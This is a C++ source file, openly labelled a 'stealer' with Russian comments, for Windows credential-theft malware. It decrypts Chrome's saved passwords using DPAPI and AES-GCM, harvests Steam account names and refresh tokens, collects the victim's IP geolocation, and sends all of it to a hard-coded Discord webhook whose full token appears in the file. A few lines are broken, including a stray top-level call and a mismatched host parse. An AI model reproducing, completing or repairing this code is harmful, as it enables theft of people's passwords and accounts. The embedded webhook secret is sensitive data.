// stealer_v2.cpp
#include <windows.h>
#include <wininet.h>
#include <wincrypt.h>
#include <bcrypt.h>
#include <shlobj.h>
#include <sqlite3.h>
#include <fstream>
#include <string>
#include <vector>
#include <sstream>
#include <iomanip>
#include <cstdio>
#include <iostream>

#pragma comment(lib, "wininet.lib")
#pragma comment(lib, "crypt32.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "user32.lib")

// ВСТАВЬ СЮДА СВОЙ НОВЫЙ WEBHOOK URL
const std::string WEBHOOK_URL = "https://discordapp.com/api/webhooks/1575611840275152996/X8Of6VtN2Dk-snuu79yIGfBsZSGGvrji19BSiYkJh5ZnduM1onoxwbCax5F-BMjnq9ji";
SendToDiscord("{\"content\":\"**ТЕСТ СВЯЗИ**\\nЕсли ты это видишь, вебхук работает!\"}");

// ---------- УТИЛИТЫ ----------
std::string GetEnv(const char* name) {
    char buf[1024]; DWORD len = GetEnvironmentVariableA(name, buf, sizeof(buf));
    return len ? std::string(buf, len) : "";
}

std::string ReadFile(const std::string& path) {
    std::ifstream f(path, std::ios::binary);
    if (!f) return "";
    std::ostringstream ss; ss << f.rdbuf();
    return ss.str();
}

std::string JsonEscape(const std::string& s) {
    std::string out;
    for (unsigned char c : s) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (c < 0x20) { char b[8]; sprintf_s(b, sizeof(b), "\\u%04x", c); out += b; }
                else out += c;
        }
    }
    return out;
}

// ---------- DPAPI ----------
std::vector<BYTE> DpapiDecrypt(const std::vector<BYTE>& data) {
    DATA_BLOB in = { (DWORD)data.size(), (BYTE*)data.data() };
    DATA_BLOB out = {};
    if (!CryptUnprotectData(&in, NULL, NULL, NULL, NULL, 0, &out)) return {};
    std::vector<BYTE> result(out.pbData, out.pbData + out.cbData);
    LocalFree(out.pbData);
    return result;
}

// ---------- AES-256-GCM ----------
std::string AesGcmDecrypt(const std::vector<BYTE>& key, const std::vector<BYTE>& iv,
                          const std::vector<BYTE>& ciphertext, const std::vector<BYTE>& tag) {
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    std::string result;

    if (!BCRYPT_SUCCESS(BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0))) return "";
    BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                      sizeof(BCRYPT_CHAIN_MODE_GCM), 0);

    DWORD keyObjSize = 0, cbData = 0;
    BCryptGetProperty(hAlg, BCRYPT_OBJECT_LENGTH, (PUCHAR)&keyObjSize, sizeof(keyObjSize), &cbData, 0);
    std::vector<BYTE> keyObj(keyObjSize);

    if (!BCRYPT_SUCCESS(BCryptGenerateSymmetricKey(hAlg, &hKey, keyObj.data(), keyObjSize,
                                                   (PUCHAR)key.data(), (ULONG)key.size(), 0))) {
        BCryptCloseAlgorithmProvider(hAlg, 0); return "";
    }

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;
    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
    authInfo.pbNonce = (PUCHAR)iv.data();
    authInfo.cbNonce = (ULONG)iv.size();
    authInfo.pbTag = (PUCHAR)tag.data();
    authInfo.cbTag = (ULONG)tag.size();

    std::vector<BYTE> plain(ciphertext.size());
    ULONG plainLen = 0;
    if (BCRYPT_SUCCESS(BCryptDecrypt(hKey, (PUCHAR)ciphertext.data(), (ULONG)ciphertext.size(),
                                     &authInfo, NULL, 0, plain.data(), (ULONG)plain.size(), &plainLen, 0)))
        result.assign((char*)plain.data(), plainLen);

    BCryptDestroyKey(hKey);
    BCryptCloseAlgorithmProvider(hAlg, 0);
    return result;
}

// ---------- CHROME ----------
std::string GetChromePath() {
    return GetEnv("LOCALAPPDATA") + "\\Google\\Chrome\\User Data";
}

std::vector<BYTE> GetChromeMasterKey() {
    std::string content = ReadFile(GetChromePath() + "\\Local State");
    if (content.empty()) return {};
    size_t pos = content.find("\"encrypted_key\"");
    if (pos == std::string::npos) return {};
    pos = content.find('"', pos + 15);
    if (pos == std::string::npos) return {};
    size_t end = content.find('"', pos + 1);
    std::string b64 = content.substr(pos + 1, end - pos - 1);

    DWORD outLen = 0;
    CryptStringToBinaryA(b64.c_str(), (DWORD)b64.length(), CRYPT_STRING_BASE64, NULL, &outLen, NULL, NULL);
    std::vector<BYTE> decoded(outLen);
    CryptStringToBinaryA(b64.c_str(), (DWORD)b64.length(), CRYPT_STRING_BASE64, decoded.data(), &outLen, NULL, NULL);
    decoded.resize(outLen);

    if (decoded.size() > 5 && memcmp(decoded.data(), "DPAPI", 5) == 0)
        return DpapiDecrypt(std::vector<BYTE>(decoded.begin() + 5, decoded.end()));
    return {};
}

std::string DecryptChromeValue(const std::vector<BYTE>& masterKey, const std::vector<BYTE>& encrypted) {
    if (encrypted.size() < 15) return "";
    if (memcmp(encrypted.data(), "v10", 3) != 0 && memcmp(encrypted.data(), "v11", 3) != 0)
        return "";
    std::vector<BYTE> iv(encrypted.begin() + 3, encrypted.begin() + 15);
    if (encrypted.size() < 15 + 16) return "";
    std::vector<BYTE> ciphertext(encrypted.begin() + 15, encrypted.end() - 16);
    std::vector<BYTE> tag(encrypted.end() - 16, encrypted.end());
    return AesGcmDecrypt(masterKey, iv, ciphertext, tag);
}

std::string CopyDB(const std::string& src) {
    std::string dst = GetEnv("TEMP") + "\\" + std::to_string(GetTickCount()) + ".db";
    CopyFileA(src.c_str(), dst.c_str(), FALSE);
    return dst;
}

std::vector<std::string> ReadChromeLogins() {
    std::vector<std::string> result;
    std::string dbPath = CopyDB(GetChromePath() + "\\Default\\Login Data");
    sqlite3* db = nullptr;
    if (sqlite3_open(dbPath.c_str(), &db) != SQLITE_OK) return result;

    std::vector<BYTE> masterKey = GetChromeMasterKey();
    if (masterKey.empty()) { sqlite3_close(db); return result; }

    sqlite3_stmt* stmt = nullptr;
    if (sqlite3_prepare_v2(db, "SELECT origin_url, username_value, password_value FROM logins", -1, &stmt, NULL) == SQLITE_OK) {
        while (sqlite3_step(stmt) == SQLITE_ROW) {
            std::string url = (const char*)sqlite3_column_text(stmt, 0);
            std::string user = (const char*)sqlite3_column_text(stmt, 1);
            const void* blob = sqlite3_column_blob(stmt, 2);
            int blobLen = sqlite3_column_bytes(stmt, 2);
            if (!blob || blobLen <= 0) continue;
            std::vector<BYTE> enc((BYTE*)blob, (BYTE*)blob + blobLen);
            std::string pass = DecryptChromeValue(masterKey, enc);
            if (!pass.empty())
                result.push_back(url + " | " + user + " : " + pass);
        }
        sqlite3_finalize(stmt);
    }
    sqlite3_close(db);
    DeleteFileA(dbPath.c_str());
    return result;
}

// ---------- STEAM ----------
std::vector<std::string> ReadSteam() {
    std::vector<std::string> result;
    std::string steamPath = GetEnv("ProgramFiles(x86)") + "\\Steam";
    if (GetFileAttributesA(steamPath.c_str()) == INVALID_FILE_ATTRIBUTES)
        steamPath = GetEnv("ProgramFiles") + "\\Steam";
    if (GetFileAttributesA(steamPath.c_str()) == INVALID_FILE_ATTRIBUTES) return result;

    std::string loginUsers = ReadFile(steamPath + "\\config\\loginusers.vdf");
    if (!loginUsers.empty()) {
        size_t pos = 0;
        while ((pos = loginUsers.find("\"AccountName\"", pos)) != std::string::npos) {
            size_t q1 = loginUsers.find('"', pos + 13);
            size_t q2 = loginUsers.find('"', q1 + 1);
            if (q1 != std::string::npos && q2 != std::string::npos) {
                std::string acc = loginUsers.substr(q1 + 1, q2 - q1 - 1);
                result.push_back("Steam Account: " + acc);
            }
            pos = q2 != std::string::npos ? q2 : pos + 1;
        }
        pos = 0;
        while ((pos = loginUsers.find("\"PersonaName\"", pos)) != std::string::npos) {
            size_t q1 = loginUsers.find('"', pos + 13);
            size_t q2 = loginUsers.find('"', q1 + 1);
            if (q1 != std::string::npos && q2 != std::string::npos)
                result.push_back("Persona: " + loginUsers.substr(q1 + 1, q2 - q1 - 1));
            pos = q2 != std::string::npos ? q2 : pos + 1;
        }
    }

    std::string config = ReadFile(steamPath + "\\config\\config.vdf");
    if (!config.empty()) {
        size_t pos = config.find("RefreshToken");
        if (pos != std::string::npos) {
            size_t q1 = config.find('"', pos + 12);
            size_t q2 = config.find('"', q1 + 1);
            if (q1 != std::string::npos && q2 != std::string::npos)
                result.push_back("Steam RefreshToken: " + config.substr(q1 + 1, q2 - q1 - 1));
        }
    }
    return result;
}

// ---------- ГЕОЛОКАЦИЯ (по IP) ----------
std::string HttpGet(const std::string& url) {
    HINTERNET hNet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hNet) return "";
    HINTERNET hUrl = InternetOpenUrlA(hNet, url.c_str(), NULL, 0, 0, 0);
    if (!hUrl) { InternetCloseHandle(hNet); return ""; }
    std::string result; char buf[1024]; DWORD read = 0;
    while (InternetReadFile(hUrl, buf, sizeof(buf) - 1, &read) && read > 0)
        result.append(buf, read);
    InternetCloseHandle(hUrl); InternetCloseHandle(hNet);
    return result;
}

std::string GetGeo() {
    std::string resp = HttpGet("http://ip-api.com/json/?fields=status,country,regionName,city,zip,lat,lon,isp,query");
    if (resp.empty()) return "geo: unavailable";
    
    auto extract = [&](const std::string& key) -> std::string {
        size_t pos = resp.find("\"" + key + "\"");
        if (pos == std::string::npos) return "";
        pos = resp.find(':', pos);
        if (pos == std::string::npos) return "";
        pos++;
        while (pos < resp.size() && (resp[pos] == ' ' || resp[pos] == '"')) pos++;
        size_t end = pos;
        while (end < resp.size() && resp[end] != '"' && resp[end] != ',' && resp[end] != '}') end++;
        return resp.substr(pos, end - pos);
    };
    
    std::ostringstream ss;
    ss << "IP: " << extract("query") << "\n";
    ss << "Country: " << extract("country") << "\n";
    ss << "Region: " << extract("regionName") << "\n";
    ss << "City: " << extract("city") << "\n";
    ss << "ZIP: " << extract("zip") << "\n";
    ss << "ISP: " << extract("isp") << "\n";
    ss << "Coords: " << extract("lat") << ", " << extract("lon");
    return ss.str();
}

// ---------- ОТПРАВКА ----------
bool SendToDiscord(const std::string& json) {
    std::string path = WEBHOOK_URL.substr(WEBHOOK_URL.find("discord.com") + 11);
    HINTERNET hNet = InternetOpenA("Mozilla/5.0", INTERNET_OPEN_TYPE_DIRECT, NULL, NULL, 0);
    if (!hNet) return false;
    HINTERNET hConn = InternetConnectA(hNet, "discord.com", INTERNET_DEFAULT_HTTPS_PORT, NULL, NULL, INTERNET_SERVICE_HTTP, 0, 0);
    if (!hConn) { InternetCloseHandle(hNet); return false; }
    DWORD flags = INTERNET_FLAG_SECURE | INTERNET_FLAG_RELOAD | INTERNET_FLAG_NO_CACHE_WRITE;
    HINTERNET hReq = HttpOpenRequestA(hConn, "POST", path.c_str(), NULL, NULL, NULL, flags, 0);
    if (!hReq) { InternetCloseHandle(hConn); InternetCloseHandle(hNet); return false; }
    std::string headers = "Content-Type: application/json\r\n";
    BOOL ok = HttpSendRequestA(hReq, headers.c_str(), (DWORD)headers.length(), (LPVOID)json.c_str(), (DWORD)json.length());
    InternetCloseHandle(hReq); InternetCloseHandle(hConn); InternetCloseHandle(hNet);
    return ok != FALSE;
}

void SendChunked(const std::string& title, const std::vector<std::string>& lines) {
    std::string chunk;
    for (const auto& line : lines) {
        if (chunk.size() + line.size() + 2 > 1900) {
            SendToDiscord("{\"content\":\"**" + JsonEscape(title) + "**\\n```\\n" + JsonEscape(chunk) + "\\n```\"}");
            chunk.clear(); Sleep(500);
        }
        chunk += line + "\n";
    }
    if (!chunk.empty())
        SendToDiscord("{\"content\":\"**" + JsonEscape(title) + "**\\n```\\n" + JsonEscape(chunk) + "\\n```\"}");
}

int main() {
    // Оставляем консоль видимой для отладки!
    SetConsoleOutputCP(1251); // Чтобы русский текст не был кракозябрами
    std::cout << "--- СТАРТ СТИЛЕРА ---\n";

    std::cout << "[+] Собираем гео...\n";
    std::string geo = GetGeo();
    std::cout << "[+] Гео: " << geo << "\n";
    SendToDiscord("{\"content\":\"**Location**\\n```\\n" + JsonEscape(geo) + "\\n```\"}");
    Sleep(1000);

    std::cout << "[+] Читаем Chrome...\n";
    auto logins = ReadChromeLogins();
    std::cout << "[+] Найдено паролей: " << logins.size() << "\n";
    if (!logins.empty()) SendChunked("Chrome Passwords (plaintext)", logins);

    std::cout << "[+] Читаем Steam...\n";
    auto steam = ReadSteam();
    std::cout << "[+] Найдено Steam: " << steam.size() << "\n";
    if (!steam.empty()) SendChunked("Steam", steam);

    std::cout << "\n--- РАБОТА ЗАВЕРШЕНА. Нажми Enter для выхода. ---\n";
    std::cin.get();
    return 0;
}
